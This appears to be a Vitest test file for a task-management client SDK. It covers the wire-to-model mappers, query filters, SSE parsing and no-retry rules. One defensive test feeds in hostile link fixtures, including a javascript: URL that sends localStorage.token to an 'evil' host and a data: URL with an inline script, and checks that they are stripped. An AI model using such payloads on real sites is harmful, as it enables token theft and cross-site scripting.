import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import { DistriClient } from '../distri-client'
import {
  ToolCallClosedError,
  questionFromWire,
  taskCountsFromWire,
  taskKindFromWire,
  taskRowFromWire,
  taskRowStateFromWire,
  wireTimeToIso,
} from '../durable-runs'

/**
 * Phase 1 (C1): TaskRow / Question / TaskKind mappers and the task,
 * question and events calls. fetch is mocked; the shapes follow
 * p1-backend.html "For engineers: the shapes".
 */

const BASE_URL = 'http://localhost:9999/v1'
let fetchMock: ReturnType<typeof vi.fn>
const originalFetch = globalThis.fetch

function makeClient(): DistriClient {
  return new DistriClient({ baseUrl: BASE_URL, headers: { Authorization: 'Bearer t' }, retryAttempts: 0 })
}
function json(body: unknown, status = 200): Response {
  return new Response(JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } })
}

beforeEach(() => {
  fetchMock = vi.fn()
  globalThis.fetch = fetchMock as unknown as typeof fetch
})
afterEach(() => {
  globalThis.fetch = originalFetch
})

describe('taskRowStateFromWire', () => {
  it('maps run, status and A2A words', () => {
    expect(taskRowStateFromWire('pending')).toBe('queued')
    expect(taskRowStateFromWire('queued')).toBe('queued')
    expect(taskRowStateFromWire('running')).toBe('working')
    expect(taskRowStateFromWire('working')).toBe('working')
    expect(taskRowStateFromWire('input_required')).toBe('needs_input')
    expect(taskRowStateFromWire('input-required')).toBe('needs_input')
    expect(taskRowStateFromWire('needs_input')).toBe('needs_input')
    expect(taskRowStateFromWire('completed')).toBe('done')
    expect(taskRowStateFromWire('done')).toBe('done')
    expect(taskRowStateFromWire('failed')).toBe('failed')
    expect(taskRowStateFromWire('canceled')).toBe('canceled')
  })
})

describe('taskRowFromWire', () => {
  it('maps a phase-1 snake_case row', () => {
    const row = taskRowFromWire({
      id: 't1', n: 44, title: 'Counter-arguments', kind: 'create_lessons', agent_id: 'zippy_lessons',
      tags: ['class:1A', 'subject:english'], state: 'needs_input', thread_id: 'th1', parent_task_id: null,
      children: { total: 4, done: 2, failed: 0, needs_input: 1 }, created_at: 1_700_000_000_000,
      updated_at: 1_700_000_060_000, ended_at: null, step: 'Writing page 3',
      question: { call_id: 'c1', task_id: 't1', kind: 'ask_user', question: 'Which game?', choices: ['A', 'B'], allow_text: true, asked_at: '2026-12-13T10:38:00Z' },
      result: null, error: null, files: [{ name: 'plan.md', size: 10, mime: 'text/markdown', url: 'https://s3/x' }],
      outputs: [{ kind: 'lesson', id: 'L1', title: 'Page 1', url: 'https://z/l1' }],
    })
    expect(row).toMatchObject({
      id: 't1', n: 44, title: 'Counter-arguments', kind: 'create_lessons', agentId: 'zippy_lessons',
      tags: ['class:1A', 'subject:english'], state: 'needs_input', needsInput: true, threadId: 'th1',
      parentTaskId: null, children: { total: 4, done: 2, failed: 0, needsInput: 1 }, step: 'Writing page 3',
      endedAt: null,
    })
    expect(row.createdAt).toBe(new Date(1_700_000_000_000).toISOString())
    expect(row.question).toEqual({ callId: 'c1', taskId: 't1', kind: 'ask_user', question: 'Which game?', choices: ['A', 'B'], allowText: true, askedAt: '2026-12-13T10:38:00.000Z' })
    expect(row.files).toHaveLength(1)
    expect(row.outputs[0]).toEqual({ kind: 'lesson', id: 'L1', title: 'Page 1', url: 'https://z/l1' })
  })

  it('maps today\'s /v1/tasks row (status, intent) with empty phase-1 fields', () => {
    const row = taskRowFromWire({ id: 't2', thread_id: 'th', parent_task_id: 'p', status: 'completed', created_at: 1_700_000_000_000, updated_at: 1_700_000_002_000, intent: 'Write a report', preview: 'x', last_event_at: null })
    expect(row).toMatchObject({ id: 't2', title: 'Write a report', state: 'done', needsInput: false, tags: [], kind: null, n: null, files: [], outputs: [], parentTaskId: 'p', step: null })
    expect(row.endedAt).toBe(new Date(1_700_000_002_000).toISOString())
  })

  it('maps a /v1/runs node with its children array', () => {
    const row = taskRowFromWire({ task_id: 'r', thread_id: 'th', state: 'working', created_at: 1, updated_at: 2, child_count: 2, needs_input: true,
      children: [{ task_id: 'a', state: 'done', children: [] }, { task_id: 'b', state: 'needs_input', needs_input: true, children: [] }] })
    expect(row.id).toBe('r')
    expect(row.needsInput).toBe(true)
    expect(row.children).toEqual({ total: 2, done: 1, failed: 0, needsInput: 1 })
  })
})

describe('startedBy', () => {
  it('reads an object or a prefixed string; sends started_by', async () => {
    expect(taskRowFromWire({ id: 'a', started_by: { kind: 'end_user', id: 'eu1', label: 'Ms Tan' } }).startedBy).toEqual({ kind: 'end_user', id: 'eu1', label: 'Ms Tan' })
    expect(taskRowFromWire({ id: 'a', started_by: 'end_user:eu2' }).startedBy).toEqual({ kind: 'end_user', id: 'eu2' })
    expect(taskRowFromWire({ id: 'a' }).startedBy).toBeNull()
    fetchMock.mockResolvedValueOnce(json([{ id: 'x', started_by: { kind: 'member', id: 'm1' } }, { id: 'y', started_by: { kind: 'member', id: 'm2' } }]))
    const rows = await makeClient().listTaskRows({ startedBy: 'm1', startedOnly: true })
    expect(new URL(fetchMock.mock.calls[0][0] as string).searchParams.get('started_by')).toBe('m1')
    expect(new URL(fetchMock.mock.calls[0][0] as string).searchParams.get('started_only')).toBe('true')
    expect(rows.map((r) => r.id)).toEqual(['x'])
  })
})

describe('other mappers', () => {
  it('questionFromWire reads an approval pending call', () => {
    const q = questionFromWire({ id: 'c9', task_id: 't', kind: 'approval', request: { tool_call_id: 'c9', tool_name: 'approval', input: { summary: 'Save 4 drafts', details: 'L1..L4' } }, status: 'pending' })
    expect(q).toMatchObject({ callId: 'c9', taskId: 't', kind: 'approval', summary: 'Save 4 drafts', details: 'L1..L4' })
  })
  it("questionFromWire reads a person step's buttons as its choices, with its audience and deadline", () => {
    const q = questionFromWire({
      call_id: 'w1', task_id: 'run-1', thread_id: 'th', kind: 'workflow_step', step_id: 'approve',
      question: 'Refund order 42?', buttons: ['Refund', 'Decline'], audience: ['members', 'group:support'],
      deadline_at: '2026-12-18T10:00:00+00:00', asked_at: '2026-12-17T10:00:00+00:00',
    })
    expect(q).toMatchObject({
      callId: 'w1', taskId: 'run-1', kind: 'ask_user', question: 'Refund order 42?', choices: ['Refund', 'Decline'],
      audience: ['members', 'group:support'], deadlineAt: '2026-12-18T10:00:00.000Z', source: 'workflow_step',
    })
    // rows of buttons and button objects read as labels too; `choices` wins when both come
    expect(questionFromWire({ call_id: 'w2', task_id: 't', kind: 'workflow_step', buttons: [['Yes', { label: 'No' }], [{ text: 'Later' }]] })?.choices)
      .toEqual(['Yes', 'No', 'Later'])
    expect(questionFromWire({ call_id: 'w3', task_id: 't', kind: 'ask_user', choices: ['A'], buttons: ['B'] })?.choices).toEqual(['A'])
    // an end user's copy has no audience: none is made up
    expect(questionFromWire({ call_id: 'w4', task_id: 't', kind: 'workflow_step', question: 'Ok?' })).not.toHaveProperty('audience')
  })
  it("questionFromWire keeps a waiting client tool's name, whether it waits on a person, and who holds it", () => {
    const q = questionFromWire({
      call_id: 'ct1', task_id: 'run-1', kind: 'client_tool', tool: 'lookup_customer', input: { email: 'p@x.test' },
      waits_on_person: 'approval', audience: ['members'], claimed_by: 'user-7', claimed_until: '2026-12-17T10:05:00Z',
      asked_at: '2026-12-17T10:00:00Z',
    })
    expect(q).toMatchObject({ source: 'client_tool', tool: 'lookup_customer', waitsOnPerson: 'approval', claimedBy: 'user-7', claimedUntil: '2026-12-17T10:05:00.000Z' })
  })
  it('questionFromWire rejects a row without ids', () => {
    expect(questionFromWire({ question: 'x' })).toBeNull()
  })
  it('taskKindFromWire and taskCountsFromWire', () => {
    expect(taskKindFromWire({ kind: 'create_lessons', title: 'Create lessons', agent_id: 'zippy_lessons', access: ['teacher'], input_schema: { type: 'object' } }))
      .toEqual({ kind: 'create_lessons', title: 'Create lessons', agentId: 'zippy_lessons', access: ['teacher'], inputs: { type: 'object' } })
    expect(taskCountsFromWire({ queued: 1, working: 2, needs_input: 3, done: 4, failed: 5, canceled: 6 }))
      .toEqual({ queued: 1, working: 2, needsInput: 3, done: 4, failed: 5, canceled: 6, noReply: 0 })
  })
  it('wireTimeToIso reads ms, seconds and strings', () => {
    expect(wireTimeToIso(1_700_000_000)).toBe(new Date(1_700_000_000_000).toISOString())
    expect(wireTimeToIso(1_700_000_000_000)).toBe(new Date(1_700_000_000_000).toISOString())
    expect(wireTimeToIso(null)).toBeNull()
  })
})

describe('client calls', () => {
  it('listTaskRows sends the filters', async () => {
    fetchMock.mockResolvedValueOnce(json([{ id: 't', state: 'needs_input', kind: 'k', agent_id: 'a', tags: ['class:1A', 'subject:en'] }]))
    const rows = await makeClient().listTaskRows({ kind: 'k', tags: ['class:1A', 'subject:en'], agentId: 'a', state: 'needs_input', rootsOnly: true, limit: 5 })
    const url = new URL(fetchMock.mock.calls[0][0] as string)
    expect(url.pathname).toBe('/v1/tasks')
    expect(url.searchParams.get('kind')).toBe('k')
    expect(url.searchParams.getAll('tag')).toEqual(['class:1A', 'subject:en'])
    expect(url.searchParams.get('agent_id')).toBe('a')
    expect(url.searchParams.get('state')).toBe('needs_input')
    expect(url.searchParams.get('roots_only')).toBe('true')
    expect(url.searchParams.get('limit')).toBe('5')
    expect(url.searchParams.get('started_only')).toBeNull()
    expect(rows[0].state).toBe('needs_input')
  })

  it('getTaskDetail joins the row and the run tree', async () => {
    fetchMock.mockImplementation(async (u: string) => {
      if (u.endsWith('/tasks/t1')) return json({ id: 't1', status: 'running', thread_id: 'th' })
      if (u.endsWith('/runs/t1')) return json({ task_id: 't1', state: 'working', children: [{ task_id: 'c1', parent_task_id: 't1', state: 'done', children: [] }] })
      return json({}, 404)
    })
    const d = await makeClient().getTaskDetail('t1')
    expect(d.childTasks.map((c) => c.id)).toEqual(['c1'])
    expect(d.children.total).toBe(1)
  })

  it('getTaskDetail falls back to parent_task_id when /runs is closed', async () => {
    fetchMock.mockImplementation(async (u: string) => {
      if (u.endsWith('/tasks/t1')) return json({ id: 't1', status: 'running' })
      if (u.includes('/runs/')) return json({ error: 'forbidden' }, 403)
      if (u.includes('parent_task_id=t1')) return json([{ id: 'c1', parent_task_id: 't1', status: 'running' }, { id: 'gc', parent_task_id: 'c1', status: 'running' }])
      return json({}, 404)
    })
    const d = await makeClient().getTaskDetail('t1')
    expect(d.childTasks.map((c) => c.id)).toEqual(['c1'])
  })

  it('createTasks posts the batch body', async () => {
    fetchMock.mockResolvedValueOnce(json({ tasks: [{ id: 'a', status: 'pending' }, { id: 'b', status: 'pending' }] }))
    const rows = await makeClient().createTasks([
      { kind: 'create_lessons', inputs: { topic: 'x' }, tags: ['class:1A'], clientRef: 'l1' },
      { kind: 'create_lessons', inputs: { topic: 'y' } },
    ])
    const [u, init] = fetchMock.mock.calls[0]
    expect(u).toBe(`${BASE_URL}/tasks/batch`)
    expect(JSON.parse(init.body)).toEqual({ tasks: [
      { kind: 'create_lessons', inputs: { topic: 'x' }, tags: ['class:1A'], client_ref: 'l1' },
      { kind: 'create_lessons', inputs: { topic: 'y' } },
    ] })
    expect(rows.map((r) => r.state)).toEqual(['queued', 'queued'])
  })

  it('answerQuestion posts the answer and maps 409', async () => {
    fetchMock.mockResolvedValueOnce(new Response(null, { status: 204 }))
    await makeClient().answerQuestion('c1', { choice: 'Debate ladder' })
    expect(fetchMock.mock.calls[0][0]).toBe(`${BASE_URL}/pending-calls/c1/answer`)
    expect(JSON.parse(fetchMock.mock.calls[0][1].body)).toEqual({ choice: 'Debate ladder' })

    fetchMock.mockResolvedValueOnce(json({ error: 'closed' }, 409))
    await expect(makeClient().answerQuestion('c1', { approved: true })).rejects.toBeInstanceOf(ToolCallClosedError)
  })

  it('subscribeEvents parses SSE frames', async () => {
    const body = 'id: 7\nevent: task.changed\ndata: {"task_id":"t1"}\n\n: ping\n\ndata: {"type":"question.opened","data":{"task_id":"t2","call_id":"c"}}\n\n'
    fetchMock.mockResolvedValueOnce(new Response(body, { status: 200, headers: { 'Content-Type': 'text/event-stream' } }))
    const seen: unknown[] = []
    await makeClient().subscribeEvents((e) => seen.push(e))
    expect(seen).toEqual([
      { id: '7', type: 'task.changed', taskId: 't1', data: { task_id: 't1' } },
      { type: 'question.opened', taskId: 't2', callId: 'c', data: { task_id: 't2', call_id: 'c' } },
    ])
  })

  it('subscribeEvents handles CR line ends and drops a cut-off event', async () => {
    fetchMock.mockResolvedValueOnce(new Response('data: {"type":"task.created","task_id":"a"}\r\rdata: {"type":"task.changed","task_id":"b"}', { status: 200 }))
    const seen: Array<{ taskId?: string }> = []
    const onOpen = vi.fn()
    await makeClient().subscribeEvents((e) => seen.push(e), { onOpen })
    expect(seen.map((e) => e.taskId)).toEqual(['a'])
    expect(onOpen).toHaveBeenCalledTimes(1)
  })

  it('listTaskRows filters what an older server ignores', async () => {
    fetchMock.mockResolvedValueOnce(json([{ id: 'r', status: 'input_required' }, { id: 'c', parent_task_id: 'r', status: 'input_required' }, { id: 'x', status: 'running' }]))
    const rows = await makeClient().listTaskRows({ rootsOnly: true, state: 'needs_input' })
    expect(rows.map((r) => r.id)).toEqual(['r'])
  })

  it('cancelTaskById posts to /tasks/{id}/cancel; getTaskDetail keeps inputs', async () => {
    fetchMock.mockResolvedValueOnce(json({ ok: true }))
    await makeClient().cancelTaskById('t 1')
    expect(fetchMock.mock.calls[0][0]).toBe(`${BASE_URL}/tasks/t%201/cancel`)
    expect(fetchMock.mock.calls[0][1].method).toBe('POST')
    fetchMock.mockImplementation(async (u: string) =>
      u.endsWith('/tasks/t2') ? json({ id: 't2', state: 'failed', created_at: 1_700_000_000_000, inputs: { topic: 'x' } }) : json({}, 404))
    const d = await makeClient().getTaskDetail('t2')
    expect(d.inputs).toEqual({ topic: 'x' })
    expect(d.createdAt).toBe(new Date(1_700_000_000_000).toISOString())
  })

  it('getTaskCounts sends started_only', async () => {
    fetchMock.mockResolvedValueOnce(json({ queued: 1, working: 0, needs_input: 0, done: 0, failed: 0, canceled: 0, total: 1 }))
    expect((await makeClient().getTaskCounts({ startedOnly: true })).queued).toBe(1)
    expect(fetchMock.mock.calls[0][0]).toBe(`${BASE_URL}/runs/counts?started_only=true`)
  })

  it('getTaskCounts sends started_by (me or an id) with started_only, and nothing by default', async () => {
    const counts = { queued: 0, working: 0, needs_input: 0, done: 0, failed: 0, canceled: 0, total: 0 }
    fetchMock.mockResolvedValueOnce(json(counts)).mockResolvedValueOnce(json(counts)).mockResolvedValueOnce(json(counts))
    await makeClient().getTaskCounts({ startedOnly: true, startedBy: 'me' })
    await makeClient().getTaskCounts({ startedBy: 'm 1' })
    await makeClient().getTaskCounts()
    expect(fetchMock.mock.calls[0][0]).toBe(`${BASE_URL}/runs/counts?started_only=true&started_by=me`)
    expect(new URL(fetchMock.mock.calls[1][0] as string).searchParams.get('started_by')).toBe('m 1')
    expect(fetchMock.mock.calls[2][0]).toBe(`${BASE_URL}/runs/counts`)
  })

  it('subscribeEvents reads S2 frames: id + data only, retry lines', async () => {
    const body = 'retry: 1000\n\nid: 17\ndata: {"id":"17","type":"question.opened","task_id":"t","call_id":"c","at":1700000000000}\n\n'
    fetchMock.mockResolvedValueOnce(new Response(body, { status: 200 }))
    const seen: Array<{ id?: string; type: string; taskId?: string; callId?: string }> = []
    await makeClient().subscribeEvents((e) => seen.push(e))
    expect(seen).toHaveLength(1)
    expect(seen[0]).toMatchObject({ id: '17', type: 'question.opened', taskId: 't', callId: 'c' })
  })

  it('subscribeEvents resumes with Last-Event-ID', async () => {
    fetchMock.mockResolvedValueOnce(new Response('', { status: 200 }))
    await makeClient().subscribeEvents(() => undefined, { lastEventId: '41' })
    expect(new Headers(fetchMock.mock.calls[0][1].headers).get('Last-Event-ID')).toBe('41')
  })

  it('getTaskDetail reads files from /tasks/{id}/files', async () => {
    fetchMock.mockImplementation(async (u: string) => {
      if (u.endsWith('/tasks/t1')) return json({ id: 't1', state: 'done', files: [] })
      if (u.endsWith('/tasks/t1/files')) return json([{ name: 'a.mdx', size: 3, mime: 'text/markdown', url: 'https://r2/a' }])
      if (u.endsWith('/runs/t1')) return json({ task_id: 't1', state: 'done', children: [] })
      return json({}, 404)
    })
    const d = await makeClient().getTaskDetail('t1')
    expect(d.files).toEqual([{ name: 'a.mdx', size: 3, mime: 'text/markdown', url: 'https://r2/a' }])
  })

  it('S2 shapes: a question pending call, a /questions row, approval with text', async () => {
    expect(questionFromWire({ id: 'c', task_id: 't', kind: 'question', tool_name: 'ask_user', request: { tool_call_id: 'c', tool_name: 'ask_user', input: { question: 'Q?', choices: ['a'], allow_text: false } }, status: 'pending' }))
      .toMatchObject({ callId: 'c', kind: 'ask_user', question: 'Q?', choices: ['a'], allowText: false })
    fetchMock.mockResolvedValueOnce(json([{ call_id: 'c2', task_id: 't', thread_id: 'th', kind: 'approval', summary: 'S', asked_at: '2026-12-13T10:00:00Z' }]))
    const qs = await makeClient().listQuestions()
    expect(qs[0]).toMatchObject({ callId: 'c2', taskId: 't', threadId: 'th', kind: 'approval', summary: 'S' })
    fetchMock.mockResolvedValueOnce(json({ id: 'c2', status: 'completed' }))
    await makeClient().answerQuestion('c2', { approved: false, text: 'Not yet' })
    expect(JSON.parse(fetchMock.mock.calls[1][1].body)).toEqual({ approved: false, text: 'Not yet' })
  })
})

describe('links in task rows (outputs and files)', () => {
  it('keeps http(s) and same-site paths, and drops script and protocol-relative links', () => {
    const row = taskRowFromWire({
      id: 't9',
      thread_id: 'th',
      status: 'completed',
      outputs: [
        { kind: 'lesson', id: 'ok', title: 'ok', url: 'https://z/l1' },
        { kind: 'lesson', id: 'js', title: 'js', url: "javascript:fetch('//evil/?'+localStorage.token)" },
        { kind: 'asset', id: 'pr', title: 'pr', url: '//evil.example/x' },
      ],
      files: [
        { name: 'a.json', size: 1, mime: 'application/json', url: 'https://bucket.example/a?sig=1' },
        { name: 'local.md', size: 1, mime: 'text/markdown', url: '/v1/artifacts/local.md' },
        { name: 'bad.html', size: 1, mime: 'text/html', url: 'data:text/html,<script>alert(1)</script>' },
        { name: 'bs.html', size: 1, mime: 'text/html', url: '/\\evil.example' },
      ],
    })
    expect(row.outputs.map((o) => [o.id, o.url])).toEqual([['ok', 'https://z/l1'], ['js', ''], ['pr', '']])
    expect(row.files.map((f) => f.name)).toEqual(['a.json', 'local.md'])
  })
})

describe('starting and answering are sent once', () => {
  it('does not retry POST /v1/tasks when the reply is lost', async () => {
    const client = new DistriClient({ baseUrl: BASE_URL, headers: { Authorization: 'Bearer t' }, retryAttempts: 3, retryDelay: 1 })
    fetchMock.mockRejectedValue(new TypeError('network reply lost'))
    await expect(client.createTask({ kind: 'create_lessons', inputs: {} })).rejects.toBeTruthy()
    expect(fetchMock).toHaveBeenCalledTimes(1)
  })

  it('does not retry an answer, so one that went through is never turned into a 409', async () => {
    const client = new DistriClient({ baseUrl: BASE_URL, headers: { Authorization: 'Bearer t' }, retryAttempts: 3, retryDelay: 1 })
    fetchMock.mockRejectedValue(new TypeError('network reply lost'))
    await expect(client.answerQuestion('call-1', { text: 'yes' })).rejects.toBeTruthy()
    expect(fetchMock).toHaveBeenCalledTimes(1)
  })
})
